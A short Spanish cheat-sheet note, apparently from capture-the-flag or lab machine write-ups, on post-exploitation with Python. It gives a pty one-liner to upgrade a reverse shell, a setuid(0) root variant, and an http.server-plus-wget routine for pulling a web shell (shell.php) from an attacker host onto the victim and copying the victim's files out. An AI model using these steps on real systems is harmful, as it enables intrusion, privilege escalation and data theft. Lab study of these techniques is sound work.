# Python — shell interactiva y servidor HTTP

Shell rápida con `pty` y servidor de ficheros con `python3 -m http.server`.

## 15. Shell interactiva rápida con `pty`

Nada más recibir una reverse shell, antes de estabilizarla con `script`/`stty`:

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

- Da una terminal con control de TTY sin tener que hacer `Ctrl+Z` + `stty raw -echo && fg` (ver `Reverse shells.md`).
- Con SUID ya activo se puede forzar la identidad antes de abrir la shell:

  ```
  python3 -c 'import os; import pty; os.setuid(0); os.setgid(0); pty.spawn("/bin/bash")'
  ```

- Usado en **Facturación** tras la shell de `asterisk` y antes de la escalada con Fail2Ban (ver `Fail2ban-client.md`).

**Con `python3 -m http.server`** (el más rápido para servir varios archivos desde Kali; en **Domino** y **Monitor silencioso** se usó para subir `shell.php` y `pspy64`):

```
# en Kali (desde la carpeta que quieres compartir)
python3 -m http.server 80

# en la víctima
wget http://<IP_LOCAL>/shell.php
```

- También sirve al revés: lanzarlo **en la víctima** (`python3 -m http.server 8080`) para descargar sus ficheros desde Kali con `wget http://IP_VICTIMA:8080/archivo`.
- Si el puerto 80 ya está ocupado por otro `http.server`, usar otro (`8080`).
